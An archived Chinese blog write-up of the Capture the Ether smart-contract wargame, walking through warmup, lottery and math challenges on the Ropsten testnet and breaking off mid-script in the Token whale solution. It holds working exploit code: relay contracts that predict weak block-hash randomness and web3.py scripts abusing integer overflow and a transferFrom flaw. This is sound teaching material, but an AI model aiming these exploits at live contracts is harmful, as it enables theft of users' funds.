---
title: Capture The Ether Writeup // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/Capture-The-Ether-writeup.html
published_at: '2022-05-06'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: Know it then hack it!
license: 版权归原作者所有
content_hash: sha256:ad993869c6abfd6f348d56e790d8971b172805d5e7198bd943abf4da532b3b3e
---

> **原文标题**：Capture The Ether Writeup // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/Capture-The-Ether-writeup.html>
> **发布日期**：2022-05-06 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20220507

Capture the ether 是一个适合用来入门合约的 wargame 平台。我最近一直到五一花了点时间做了下一下。 另外这里感谢 @0x9k @pikachu @xhyumiracle @iczc 给我提供的帮助。

## 平台地址

[Capture the Ether - Challenges](https://capturetheether.com/challenges/)

## Warmup

### 1. Deploy a contract

**题目描述：**

To complete this challenge, you need to:

1. Install [MetaMask](https://metamask.io/).
2. Switch to the **Ropsten test network**.
3. Get some Ropsten ether. Clicking the “buy” button in MetaMask will take you to a *faucet* that gives out free test ether.

After you’ve done that, press the red button on the left to deploy the challenge contract.

You don’t need to do anything with the contract once it’s deployed. Just click the “Check Solution” button to verify that you deployed successfully.

```
pragma solidity ^0.4.21;

contract DeployChallenge {
    // This tells the CaptureTheFlag contract that the challenge is complete.
    function isComplete() public pure returns (bool) {
        return true;
    }
}
```

**解题**

安装完 `MetaMask` 后， 开启测试网络。

[![](./images/01.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-04-19-d8ab7eb4741c491ecc1eff595c57683a-f7da6b.png)

获取代币： 通常 `MetaMask` 切换到 Ropsten 测试网络后， 点击购买， 可以看到一个 `测试水管` ，可以从一个水龙头获取代币

水龙头： <https://faucet.metamask.io/>

但是这个水龙头我获取不到代币，最后用了 @iczc 的水龙头获取的： [ETH Testnet Faucet (chainflag.org)](https://faucet.chainflag.org/)

### 2. callme

**题目描述**

To complete this challenge, all you need to do is call a function.

The “Begin Challenge” button will deploy the following contract:

```
pragma solidity ^0.4.21;

contract CallMeChallenge {
    bool public isComplete = false;

    function callme() public {
        isComplete = true;
    }
}
```

Call the function named `callme` and then click the “Check Solution” button.

Enjoy this inspirational music while you work: [Call On Me](https://www.youtube.com/watch?v=7ou6MoKmxFQ).

**解题**

题目要让我们部署合约后，调用 `callme` 这个函数，意思让我们尝试与部署后的合约进行交互。

1. 部署题目合约， 得到一个 challenge 地址

[![](./images/02.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-04-19-550eea2a0bea461439192544c34f6771-5ebe66.png)
2. 安装 remix-ide 编辑器，或者使用在线的： [Remix - Ethereum IDE](https://remix.ethereum.org/#optimize=false&runs=200&evmVersion=null&version=soljson-v0.4.26+commit.4563c3fc.js&language=Solidity)

部署题目合约用来交互调用 challenge 的 callme 函数

部署方法如下

- 在文件编辑器中， contracts 文件中新建 `callme.sol`， 内容如下

  ```
  pragma solidity ^0.4.21;

  contract CallMeChallenge {
      bool public isComplete = false;

      function callme() public {
          isComplete = true;
      }
  }
  ```
- 转到编译界面，设置编译器版本，然后选择下方的编译

[![](./images/03.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-04-19-f4a985f504ea256b93d83a333dd60b8f-4b452a.png)

- 转到部署界面

选择 `injected web3` , 点击部署， 填入 `At address` , 然后就能调用对应公开方法

[![](./images/04.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-04-19-8793ce48ab30802bd5763d0217f0041d-4251d5.png)

这里有一个需要注意的地方，调用 callme 的时候记得看清楚调用的合约地址， 像图中这个地方其实调用的方法不对。应该在下面还有一个callme

### 3. Choose a nickname

**题目描述**

WARMUP: 200 POINTS

[Begin Challenge](https://capturetheether.com/challenges/warmup/nickname/#)

It’s time to set your Capture the Ether nickname! This nickname is how you’ll show up on the [leaderboard](https://capturetheether.com/leaderboard/).

The `CaptureTheEther` smart contract keeps track of a nickname for every player. To complete this challenge, set your nickname to a non-empty string. The smart contract is running on the Ropsten test network at the address `0x71c46Ed333C35e4E6c62D32dc7C8F00D125b4fee`.

Here’s the code for this challenge:

```
pragma solidity ^0.4.21;

// Relevant part of the CaptureTheEther contract.
contract CaptureTheEther {
    mapping (address => bytes32) public nicknameOf;

    function setNickname(bytes32 nickname) public {
        nicknameOf[msg.sender] = nickname;
    }
}

// Challenge contract. You don't need to do anything with this; it just verifies
// that you set a nickname for yourself.
contract NicknameChallenge {
    CaptureTheEther cte = CaptureTheEther(msg.sender);
    address player;

    // Your address gets passed in as a constructor parameter.
    function NicknameChallenge(address _player) public {
        player = _player;
    }

    // Check that the first character is not null.
    function isComplete() public view returns (bool) {
        return cte.nicknameOf(player)[0] != 0;
    }
}
```

Enjoy this inspirational music while you work: [Say My Name](https://www.youtube.com/watch?v=9YZXPs8uAB0).

**解题**

题目要求我们设置我们的 `nickname`, 调用 `setNickName` 方法即可， 但是这里函数传入的类型为 `bytes32` , 所以我们需要将我们的我们的 nickname 转为 `bytes32` ， 我这里使用在线的网站进行转换

[String To Bytes32 Online Converter (testcoins.io)](https://www.testcoins.io/str-bytes32)

转完之后， 在 remix-ide 中调用 `setNickName` 方法

[![](./images/05.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-04-19-21fdb0e204edd8a0f6cd58478bfe25c0-66ee4f.png)

## Lotteries

### 1. Guesst the number

**题目描述**

I’m thinking of a number. All you have to do is guess it.

```
pragma solidity ^0.4.21;

contract GuessTheNumberChallenge {
    uint8 answer = 42;

    function GuessTheNumberChallenge() public payable {
        require(msg.value == 1 ether);
    }

    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function guess(uint8 n) public payable {
        require(msg.value == 1 ether);

        if (n == answer) {
            msg.sender.transfer(2 ether);
        }
    }
}
```

Enjoy this inspirational music while you work: [Guessing Games](https://www.youtube.com/watch?v=jgJPSjt1L1M).

**解题**

让我猜 `answer` 的值是多少， 如果猜对则 `tansfer` , 代码里的 `answer` 是写死的 42 ，那么猜 42 即可 。然后代码中要求 `msg.value` 要求要一个 `1 ether`

[![](./images/06.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-04-19-62eea18b0be641282b2ff4dec27694cd-22b2a1.png)

### 2. Guess the secret number

**题目描述**：

Putting the answer in the code makes things a little too easy.

This time I’ve only stored the hash of the number. Good luck reversing a cryptographic hash!

```
pragma solidity ^0.4.21;

contract GuessTheSecretNumberChallenge {
    bytes32 answerHash = 0xdb81b4d58595fbbbb592d3661a34cdca14d7ab379441400cbfa1b78bc447c365;

    function GuessTheSecretNumberChallenge() public payable {
        require(msg.value == 1 ether);
    }

    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function guess(uint8 n) public payable {
        require(msg.value == 1 ether);

        if (keccak256(n) == answerHash) {
            msg.sender.transfer(2 ether);
        }
    }
}
```

Enjoy this inspirational music while you work: [Mr. Roboto](https://www.youtube.com/watch?v=uc6f_2nPSX8).

**解题**

要求 `keccak256(n) == 0xdb81b4d58595fbbbb592d3661a34cdca14d7ab379441400cbfa1b78bc447c365`, n 为用户输入，且 `msg.value == 1 ether`

n 的值为 uint 8 , 则范围为 0 - 256， 写一个脚本爆破下，爆破脚本如下：

```python
>>> from web3 import Web3
>>> for i in range(0,256):
...     if Web3.keccak(i).hex() == '0xdb81b4d58595fbbbb592d3661a34cdca14d7ab379441400cbfa1b78bc447c365':
...         print(i)
...         break
170
>>>
```

solidity 脚本参考 @0x9k PDF

```
pragma solidity ^0.4.21;

contract Test {
    bytes32 answerHash = 0xdb81b4d58595fbbbb592d3661a34cdca14d7ab379441400cbfa1b78bc447c365;

    function guess() public returns(uint8) {
        for (uint8 n = 0; n< 255; n++)
        if (keccak256(n) == answerHash) {

return n; }

} }
```

[![](./images/07.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-04-19-67a2ecc8954a228373b96eb021fe2d8a-8abc44.png)

> PS： 遇到了一个 Python3 Cryptodome 库的 keccak256 和 solidity 跑出来结果不一致的问题
> [Python and Solidity keccak256 function gives different results](https://ethereum.stackexchange.com/questions/30931/python-and-solidity-keccak256-function-gives-different-results)

**参考文档**

[Web3 API — Web3.py 5.28.0 documentation (web3py.readthedocs.io)](https://web3py.readthedocs.io/en/stable/web3.main.html)

### 3. Guess the random number

**题目描述：**

This time the number is generated based on a couple fairly random sources.

```
pragma solidity ^0.4.21;

contract GuessTheRandomNumberChallenge {
    uint8 answer;

    function GuessTheRandomNumberChallenge() public payable {
        require(msg.value == 1 ether);
        answer = uint8(keccak256(block.blockhash(block.number - 1), now));
    }

    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function guess(uint8 n) public payable {
        require(msg.value == 1 ether);

        if (n == answer) {
            msg.sender.transfer(2 ether);
        }
    }
}
```

Enjoy this inspirational music while you work: [The Random Song](https://www.youtube.com/watch?v=9ZkzZIUiHzs).

**解题**

该题与上一个题的区别是， 这个题目的 answer 由 `uint8(keccak256(block.blockhash(block.number - 1), now));` 计算而得。搜了下相关 api ， 这个代码版本为 0.4.21 ：

- `block.blockhash()` is now `blockhash()` hash of the given block when `blocknumber` is one of the 256 most recent blocks; otherwise returns zero
- `now` is `block.timestamp` : current block number
- `block.number` (`uint`): current block number

由于合约的内容都是公开的，因此我们可以在合约对应的 `stroge` 里找到 number。 这里有几种方案

1. 用 solidity 写一个交互代码
2. 用 Python 的 web3 写一个脚本

我这里使用 web3 写一个交互脚本，由于web3.py 因为自身不会作为一个区块链的节点存在，因此它需要有一个节点用来存取区块链上的资料。一般来说最安全的方式应该是自己使用 geth 或者 parity 来自建节点，不过如果在不想要自建节点的状况时，可以考虑看看 infura 提供的 HTTP 节点服务。

我这里到 [Infura](https://infura.io/dashboard/ethereum/d9f539bb96ba42c083d610b61d9be812/settings) 注册一个账号， 然后获取对应的 API Key

脚本内容如下：

```python
from web3 import Web3

infura_url = 'https://mainnet.infura.io/v3/[api_key]'
web3 = Web3(Web3.HTTPProvider(infura_url))

address = 'XXXX' # blockchain address ， 题目部署后的地址
a = web3.eth.getStorageAt(address, 1)
print(a)
```

**参考资料**

[web3.eth API — Web3.py 5.28.0 documentation (web3py.readthedocs.io)](https://web3py.readthedocs.io/en/stable/web3.eth.html?highlight=getStorageAt#web3.eth.Eth.getStorageAt)
[Capture Ether: Guess the Random Number on a Smart Contract | by Tomás | Better Programming](https://betterprogramming.pub/capture-the-ether-guess-the-random-number-2ebb8c9c0347)
[Let’s Play — Capture the Ether : Lotteries (Part I) | by Forest Fang | Medium](https://medium.com/@saurfang/lets-play-capture-the-ether-lotteries-part-i-4e0b40687efd)
[通过 web3.py 用 Python 存取 Ethereum-51CTO.COM](https://developer.51cto.com/article/706745.html)

### 4. Guess the new number

**题目描述：**

The number is now generated on-demand when a guess is made.

```
pragma solidity ^0.4.21;

contract GuessTheNewNumberChallenge {
    function GuessTheNewNumberChallenge() public payable {
        require(msg.value == 1 ether);
    }

    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function guess(uint8 n) public payable {
        require(msg.value == 1 ether);
        uint8 answer = uint8(keccak256(block.blockhash(block.number - 1), now));

        if (n == answer) {
            msg.sender.transfer(2 ether);
        }
    }
}
```

Enjoy this inspirational music while you work: [I Guess It’s Christmas Time](https://www.youtube.com/watch?v=Qu3aqM1BnLc).

**题解：**

这个题目的随机数是在 guess 函数调用的时候生成的。 即题目描述中 的 *generated on-demand when a guess is made* , 因此我们没法直接获取改随机值。仔细阅读代码我们发现， `answer` 由代码 `uint8(keccak256( block.blockhash(block.number - 1), now));` 生成 。通过查阅相关资料我们发现：

> **block.blockhash(block.number-1)**
>
> 有一些合约则基于负一高度区块区块哈希来产生伪随机数，这也是有缺陷的。攻击合约只要以相同代码执行，即可以产生到同样的伪随机数。
>
> 示例：< <https://etherscan.io/address/0xF767fCA8e65d03fE16D4e38810f5E5376c3372A8>>
>
> ```
> //Generate random number between 0 & maxuint256 constant private FACTOR =  1157920892373161954235709850086879078532699846656405640394575840079131296399;function rand(uint max) constant private returns (uint256 result){  uint256 factor = FACTOR * 100 / max;  uint256 lastBlockNumber = block.number - 1;  uint256 hashVal = uint256(block.blockhash(lastBlockNumber));  return uint256((uint256(hashVal) / factor)) % max;}
> ```

因此我们只需要写一个中继合约，通过中继合约调用目标合约的相关函数，即可。中继合约需要用到 [Interfaces)](https://docs.soliditylang.org/en/v0.8.10/contracts.html#interfaces) 利用代码如下

```
pragma solidity ^0.4.21;

interface GuessTheNewNumberSolve {

    function guess(uint8 n) external payable;
}

contract GuessTheNewNumberSolver {

    address owner;
    function GuessTheNewNumberSolver() public {
        owner = msg.sender;
    }

    function solve(address _challengeAddress) public payable {

        require(msg.value == 1 ether);
        uint8 answer = uint8(keccak256(block.blockhash(block.number - 1), now));

        GuessTheNewNumberSolve challenge = GuessTheNewNumberSolve(_challengeAddress);
        challenge.guess.value(msg.value)(answer);

    }

    function withdraw() public {
        require(msg.sender == owner) ;
        owner.transfer(address(this).balance);
    }

}
```

在 remix 中部署该合约代码， 并调用 `solve` 函数

[![](./images/08.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-05-02-e6f7fb79074a3e22eb0581838edd3f66-efab90.png)

**参考资料**
[以太坊智能合约中随机数预测 - FreeBuf网络安全行业门户](https://www.freebuf.com/vuls/179173.html)
[Let’s Play — Capture the Ether : Lotteries (Part II)](https://medium.com/@saurfang/lets-play-capture-the-ether-lotteries-part-ii-478365775a34)

### 5. Predict the future

**题目描述：**

This time, you have to lock in your guess before the random number is generated. To give you a sporting chance, there are only ten possible answers.

Note that it is indeed possible to solve this challenge without losing any ether.

```
pragma solidity ^0.4.21;

contract PredictTheFutureChallenge {
    address guesser;
    uint8 guess;
    uint256 settlementBlockNumber;

    function PredictTheFutureChallenge() public payable {
        require(msg.value == 1 ether);
    }

    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function lockInGuess(uint8 n) public payable {
        require(guesser == 0);
        require(msg.value == 1 ether);

        guesser = msg.sender;
        guess = n;
        settlementBlockNumber = block.number + 1;
    }

    function settle() public {
        require(msg.sender == guesser);
        require(block.number > settlementBlockNumber);

        uint8 answer = uint8(keccak256(block.blockhash(block.number - 1), now)) % 10;

        guesser = 0;
        if (guess == answer) {
            msg.sender.transfer(2 ether);
        }
    }
}
```

**解题：**

， 题目要求先通过 `lockInGuess` 下注， 然后调用 `settle` 开奖。 由于

```
require(block.number > settlementBlockNumber);

uint8 answer = uint8(keccak256(block.blockhash(block.number - 1), now)) % 10;
```

这部分代码的存在，我们无法直接通过预测来解决这个题目。 但是由于 `answer` 范围为 0 - 9， 我们可以先 lock 一个值， 然后当觉得时机合适的，即 `answer == uint8(keccak256(block.blockhash(block.number - 1), now)) % 10;` 的时候，我们再调用 `settle` 。

1. 首先编写一个中继合约， 合约内容要能调用 challenge 的 lock 以及`settle`， 在合约中调用 settle 前要判断下是否时机符合
2. 编写一个 web3 脚本， 来调用中继合约的判断函数， 当 challenge 的 `isComplete` 已经被调用后， 就退出脚本

PS: 编写 web3 python3 脚本所需要的 API JSON 可在 Remix 中导出。

**code：**

```
pragma solidity ^0.4.21;

interface IGuessTheNewNumberChallenge {
    function isComplete() external view returns (bool);
    function lockInGuess(uint8 n) external payable;
    function settle() external;
}

contract GuessTheNumberSolver {
    address owner;

    function GuessTheNumberSolver() public {
        owner = msg.sender;
    }

    function lockInGuess(address _addr, uint8 n) public payable {
        require(msg.value == 1 ether);
        IGuessTheNewNumberChallenge challenge = IGuessTheNewNumberChallenge(_addr);

        challenge.lockInGuess.value(msg.value)(n);
    }

    function settle(address _addr, uint8 n ) public payable {
        uint8 answer = uint8(keccak256(block.blockhash(block.number - 1), now)) % 10;
        if (answer == n ){
            IGuessTheNewNumberChallenge challenge = IGuessTheNewNumberChallenge(_addr);
            challenge.settle();
        }
    }

    function() public payable {}

    function withdraw() public {
        require(msg.sender == owner) ;
        owner.transfer(address(this).balance);
    }

}
```

### 6. Predict the block hash

**题目描述：**

Guessing an 8-bit number is apparently too easy. This time, you need to predict the entire 256-bit block hash for a future block.

```
pragma solidity ^0.4.21;

contract PredictTheBlockHashChallenge {
    address guesser;
    bytes32 guess;
    uint256 settlementBlockNumber;

    function PredictTheBlockHashChallenge() public payable {
        require(msg.value == 1 ether);
    }

    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function lockInGuess(bytes32 hash) public payable {
        require(guesser == 0);
        require(msg.value == 1 ether);

        guesser = msg.sender;
        guess = hash;
        settlementBlockNumber = block.number + 1;
    }

    function settle() public {
        require(msg.sender == guesser);
        require(block.number > settlementBlockNumber);

        bytes32 answer = block.blockhash(settlementBlockNumber);

        guesser = 0;
        if (guess == answer) {
            msg.sender.transfer(2 ether);
        }
    }
}
```

Enjoy this inspirational music while you work: [Get Lucky](https://www.youtube.com/watch?v=VbTrdj7vPGU).

**解题：**

根据黄皮书对 `BLOCKHASH`  的定义：只能获取最近 256 个区块的哈希，超出时返回 0

所以我们可以先猜 0 的 hash， 然后等他超过 256 个区块，再来开奖。 可以用 python3 web3直接实现利用。

```python
from web3 import Web3 ,HTTPProvider
import json
import time

challenge_addr = ""
wallet_addr = ""
wallet_private_key = ""

challenge_api = '''[
	{
		"constant": false,
		"inputs": [],
		"name": "settle",
		"outputs": [],
		"payable": false,
		"stateMutability": "nonpayable",
		"type": "function"
	},
	{
		"constant": true,
		"inputs": [],
		"name": "isComplete",
		"outputs": [
			{
				"name": "",
				"type": "bool"
			}
		],
		"payable": false,
		"stateMutability": "view",
		"type": "function"
	},
	{
		"constant": false,
		"inputs": [
			{
				"name": "hash",
				"type": "bytes32"
			}
		],
		"name": "lockInGuess",
		"outputs": [],
		"payable": true,
		"stateMutability": "payable",
		"type": "function"
	},
	{
		"inputs": [],
		"payable": true,
		"stateMutability": "payable",
		"type": "constructor"
	}
]
'''

w3 = Web3(HTTPProvider("https://ropsten.infura.io/v3/[key]"))

contract = w3.eth.contract(address = challenge_addr, abi = json.loads(challenge_api))
acct = w3.eth.account.from_key(wallet_private_key)

my_guess_hash = "0000000000000000000000000000000000000000000000000000000000000000"

print(w3.eth.getTransactionCount(acct.address))

print(contract.all_functions())

tx = contract.functions.lockInGuess(my_guess_hash).buildTransaction(
    {
            "value":  Web3.toWei(1, 'ether'),
            "gas": 3000000,
            "gasPrice": w3.eth.gasPrice,
            "nonce": w3.eth.getTransactionCount(acct.address) ,
            "chainId": 3
    }
)

signed = acct.signTransaction(tx)
tx_id = w3.eth.sendRawTransaction(signed.rawTransaction)

print(w3.eth.wait_for_transaction_receipt(tx_id, timeout=  300 ))
```

## Math

### 1. Token sale

**题目描述：**

This token contract allows you to buy and sell tokens at an even exchange rate of 1 token per ether.

The contract starts off with a balance of 1 ether. See if you can take some of that away.

```
pragma solidity ^0.4.21;

contract TokenSaleChallenge {
    mapping(address => uint256) public balanceOf;
    uint256 constant PRICE_PER_TOKEN = 1 ether;

    function TokenSaleChallenge(address _player) public payable {
        require(msg.value == 1 ether);
    }

    function isComplete() public view returns (bool) {
        return address(this).balance < 1 ether;
    }

    function buy(uint256 numTokens) public payable {
        require(msg.value == numTokens * PRICE_PER_TOKEN);

        balanceOf[msg.sender] += numTokens;
    }

    function sell(uint256 numTokens) public {
        require(balanceOf[msg.sender] >= numTokens);

        balanceOf[msg.sender] -= numTokens;
        msg.sender.transfer(numTokens * PRICE_PER_TOKEN);
    }
}
```

Enjoy this inspirational music while you work: [~~Sale~~ Sail](https://www.youtube.com/watch?v=tgIqecROs5M).

**解题：**

`buy` 函数中的乘法存在溢出， 因此我们可以低买高卖 。 此处的msg.value是以ether为单位，因为一个PRICE_PRE_TOKEN就是1 ether，这里我们需要明白在以太坊里最小的单位是wei，所以此处的1 ether事实上也就是10^18 wei，即其值的大小为10^18 wei，这样就满足我们溢出的条件了，因为以太坊处理数据是以256位为单位，我们传入一个较大的numTokens，乘法运算溢出后所需的mag.value就非常小了， 直接利用 Python 脚本解决这个题目。

```python
from socket import timeout
from web3 import Web3 ,HTTPProvider
import json
import time

challenge_addr = "0x0e27e17Ab06db38134825299a2bA0A3749Ea810c"
wallet_addr = "0x5b667caAC1E53411D9b87Fc39eEe2F881FDDF589"
wallet_private_key = ""

challenge_api = '''[
	{
		"constant": true,
		"inputs": [
			{
				"name": "",
				"type": "address"
			}
		],
		"name": "balanceOf",
		"outputs": [
			{
				"name": "",
				"type": "uint256"
			}
		],
		"payable": false,
		"stateMutability": "view",
		"type": "function"
	},
	{
		"constant": true,
		"inputs": [],
		"name": "isComplete",
		"outputs": [
			{
				"name": "",
				"type": "bool"
			}
		],
		"payable": false,
		"stateMutability": "view",
		"type": "function"
	},
	{
		"constant": false,
		"inputs": [
			{
				"name": "numTokens",
				"type": "uint256"
			}
		],
		"name": "buy",
		"outputs": [],
		"payable": true,
		"stateMutability": "payable",
		"type": "function"
	},
	{
		"constant": false,
		"inputs": [
			{
				"name": "numTokens",
				"type": "uint256"
			}
		],
		"name": "sell",
		"outputs": [],
		"payable": false,
		"stateMutability": "nonpayable",
		"type": "function"
	},
	{
		"inputs": [],
		"payable": true,
		"stateMutability": "payable",
		"type": "constructor"
	}
]
'''

w3 = Web3(HTTPProvider("https://ropsten.infura.io/v3/[key]"))

contract = w3.eth.contract(address = challenge_addr, abi = json.loads(challenge_api))
acct = w3.eth.account.from_key(wallet_private_key)

min_token_number_with_overflow = 2 ** 256 // 10 ** 18 + 1
value = (min_token_number_with_overflow * 10 ** 18) % 2 ** 256

print("[*] Buying ...")

tx = contract.functions.buy(min_token_number_with_overflow).buildTransaction(
    {
        'value' : value,
        'gas' : 3000000,
        "nonce": w3.eth.getTransactionCount(acct.address) ,
    }
)

signed = acct.signTransaction(tx)
tx_id = w3.eth.sendRawTransaction(signed.rawTransaction)
receipt = w3.eth.wait_for_transaction_receipt(tx_id, timeout = 300)

if receipt['status'] == 1:
    print("[+] Bought!")
    print("[*] Selling ...")

    tx = contract.functions.sell(1).buildTransaction(
        {
            'gas' : 3000000,
            "nonce": w3.eth.getTransactionCount(acct.address) ,
        }
    )
    signed = acct.signTransaction(tx)
    tx_id = w3.eth.sendRawTransaction(signed.rawTransaction)
    receipt = w3.eth.wait_for_transaction_receipt(tx_id, timeout = 300)
    if receipt['status'] == 1:
        print("[+] Sold!")
        print(contract.functions.isComplete().call())
        print('[+] Solved')
```

### 2. Token whale

**题目描述：**

This ERC20-compatible token is hard to acquire. There’s a fixed supply of 1,000 tokens, all of which are yours to start with.

Find a way to accumulate at least 1,000,000 tokens to solve this challenge.

```
pragma solidity ^0.4.21;

contract TokenWhaleChallenge {
    address player;

    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    string public name = "Simple ERC20 Token";
    string public symbol = "SET";
    uint8 public decimals = 18;

    function TokenWhaleChallenge(address _player) public {
        player = _player;
        totalSupply = 1000;
        balanceOf[player] = 1000;
    }

    function isComplete() public view returns (bool) {
        return balanceOf[player] >= 1000000;
    }

    event Transfer(address indexed from, address indexed to, uint256 value);

    function _transfer(address to, uint256 value) internal {
        balanceOf[msg.sender] -= value;
        balanceOf[to] += value;

        emit Transfer(msg.sender, to, value);
    }

    function transfer(address to, uint256 value) public {
        require(balanceOf[msg.sender] >= value);
        require(balanceOf[to] + value >= balanceOf[to]);

        _transfer(to, value);
    }

    event Approval(address indexed owner, address indexed spender, uint256 value);

    function approve(address spender, uint256 value) public {
        allowance[msg.sender][spender] = value;
        emit Approval(msg.sender, spender, value);
    }

    function transferFrom(address from, address to, uint256 value) public {
        require(balanceOf[from] >= value);
        require(balanceOf[to] + value >= balanceOf[to]);
        require(allowance[from][msg.sender] >= value);

        allowance[from][msg.sender] -= value;
        _transfer(to, value);
    }
}
```

Enjoy this inspirational music while you work: [Tough Decisions](https://www.youtube.com/watch?v=cvcA8truev4).

**解题：**

初始账户有 1000 个token， 题目要求我们获取到 1000000 token 。 主要交易函数有两个: `transfer` 以及`transferFrom` , 这两个函数最后都调用了 `_transfer` 。通过简单审计我们发现， `_transfer` 中的 `balanceOf[msg.sender] -= value;` 是存在溢出的 。 另外我们注意到 `transferFrom` 进行了大小检， 但是检查的是 `balanceOf[from] >= value` , 但实际扣款的是 msg.sender , 因此此处存在漏洞风险。

利用思路：

1. 准备需要两个账户 （通过 metamask 新建一个账户即可 ）
2. 通过 `transfer` 向新建的账户转 balance， 多转点， 让新账户的 balance 多于主账户的即可
3. 调用 `approve` 设置 `allowance` , `spender` 为主账户，`value` 为大于后面要转的值即可 ，例如设置为 1000
4. 最后调用 `transferFrom` 函数 `from` 设置为账号 2， `to` 设置为非主账户即可， 转入一个值让其溢出即可。

```python
from web3 import Web3 ,HTTPProvider
import json
import time
from pwn import log

challenge_addr = "0xDC57892A1058d1e54c9364Ba726BB7643bdA6b2C"

MasterWalt = "0x5b667caAC1E53411D9b87Fc39eEe2F881FDDF589"
MasterPrivKey  = ""

HelpWalt = "0x0cC33CD693bf9BF609e1B7C0E88E34Ff972Afe6f"
HelpPrivKey = ""

challenge_api = '''[
	{
		"constant": true,
		"inputs": [],
		"name": "name",
		"outputs": [
			{
				"name": "",
				"type": "string"
			}
		],
		"payable": false,
		"stateMutability": "view",
		"type": "function"
	},
	{
		"constant": false,
		"inputs": [
			{
				"name": "spender",
				"type": "address"
			},
			{
				"name": "value",
				"type": "uint256"
			}
		],
		"name": "approve",
		"outputs": [],
		"payable": false,
		"stateMutability": "nonpayable",
		"type": "function"
	},
	{
		"constant": true,
		"inputs": [],
		"name": "totalSupply",
		"outputs": [
			{
				"name": "",
				"type": "uint256"
			}
		],
		"payable": false,
		"stateMutability": "view",
		"type": "function"
	},
	{
		"constant": false,
		"inputs": [
			{
				"name": "from",
				"type": "address"
			},
			{
				"name": "to",
				"type": "address"
			},
			{
				"name": "value",
				"type": "uint256"
			}
		],
		"name": "transferFrom",
		"outputs": [],
		"payable": false,
		"stateMutability": "nonpayable",
		"type": "function"
	},
	{
		"constant": true,
		"inputs": [],
		"name": "decimals",
		"outputs": [
			{
				"name": "",
				"type": "uint8"
			}
		],
		"payable": false,
		"stateMutability": "view",
		"type": "function"
	},
	{
		"constant": true,
		"inputs": [
			{
				"name": "",
				"type": "address"
			}
		],
		"name": "balanceOf",
		"outputs": [
			{
				"name": "",
				"type": "uint256"
			}
		],
		"payable": false,
		"stateMutability": "view",
		"type": "function"
	},
	{
		"constant": true,
		"inputs": [],
		"name": "symbol",
		"outputs": [
			{
				"name": "",
				"type": "string"
			}
		],
		"payable": false,
		"stateMutability": "view",
		"type": "function"
	},
	{
		"constant": false,
		"inputs": [
			{
				"name": "to",
				"type": "address"
			},
			{
				"name": "value",
				"type": "uint256"
			}
		],
		"name": "transfer",
		"outputs": [],
		"payable": false,
		"stateMutability": "nonpayable",
		"type": "function"
	},
	{
		"constant": true,
		"inputs": [],
		"name": "isComplete",
		"outputs": [
			{
				"name": "",
				"type": "bool"
			}
		],
		"payable": false,
		"stateMutability": "view",
		"type": "function"
	},
	{
		"constant": true,
		"inputs": [
			{
				"name": "",
				"type": "address"
			},
			{
				"name": "",
				"type": "address"
			}
		],
		"name": "allowance",
		"outputs": [
			{
				"name": "",
				"type": "uint256"
			}
		],
		"payable": false,
		"stateMutability": "view",
		"type": "function"
	},
	{
		"inputs": [
			{
				"name": "_player",
				"type": "address"
			}
		],
		"payable": false,
		"stateMutability": "nonpayable",
		"type": "constructor"
	},
	{
		"anonymous": false,
		"inputs": [
			{
				"indexed": true,
				"name": "from",
				"type": "address"
			},
			{
				"indexed": true,
				"name": "to",
				"type": "address"
			},
			{
				"indexed": false,
				"name": "value",
				"type": "uint256"
			}
		],
		"name": "Transfer",
		"type": "event"
	},
	{
		"anonymous": false,
		"inputs": [
			{
				"indexed": true,
				"name": "owner",
				"type": "address"
			},
			{
				"indexed": true,
				"name": "spender",
				"type": "address"
			},
			{
				"indexed": false,
				"name": "value",
				"type": "uint256"
			}
		],
		"name": "Approval",
		"type": "event"
	}
]
'''

#    function transferFrom(address from, address to, uint256 value) public {
w3 = Web3(HTTPProvider("https://ropsten.infura.io/v3/[api_key]"))

contract = w3.eth.contract(address = challenge_addr, abi = json.loads(challenge_api))

MasterAccount = w3.eth.account.from_key(MasterPrivKey)
HelpAccount   = w3.eth.account.from_key(HelpPrivKey)
# setp1
log.info("Step1 , Transfer to HELP Account: 800 value ")
#    function transfer(address to, uint256 value) public {
tx = contract.functions.transfer(HelpAccount.address, 800).buildTransaction(
    {
       'nonce' : w3.eth.getTransactionCount(MasterAccount.address),
       'gas' : 3000000
    }
)
signed =  MasterAccount.signTransaction(tx)
tx_id  =  w3.eth.sendRawTransaction(signed.rawTransaction)
receipt = w3.eth.wait_for_transaction_receipt(tx_id, timeout = 300)

if receipt['status'] != 1:
    log.failure("Step1 Failed !")
    exit(0)

# step2
log.info("Step2 , Call approve")
#    unction approve(address spender, uint256 value) public {
tx = contract.functions.approve(MasterAccount.address, 1000).buildTransaction(
    {
        'nonce' : w3.eth.getTransactionCount(HelpAccount.address),
        'gas' : 3000000
    }
)
signed = HelpAccount.signTransaction(tx)
tx_id = w3.eth.sendRawTransaction(signed.rawTransaction)
receipt = w3.eth.wait_for_transaction_receipt(tx_id, timeout = 300)
if receipt['status'] != 1:
    log.failure("Step2 Failed !")
    exit(0)

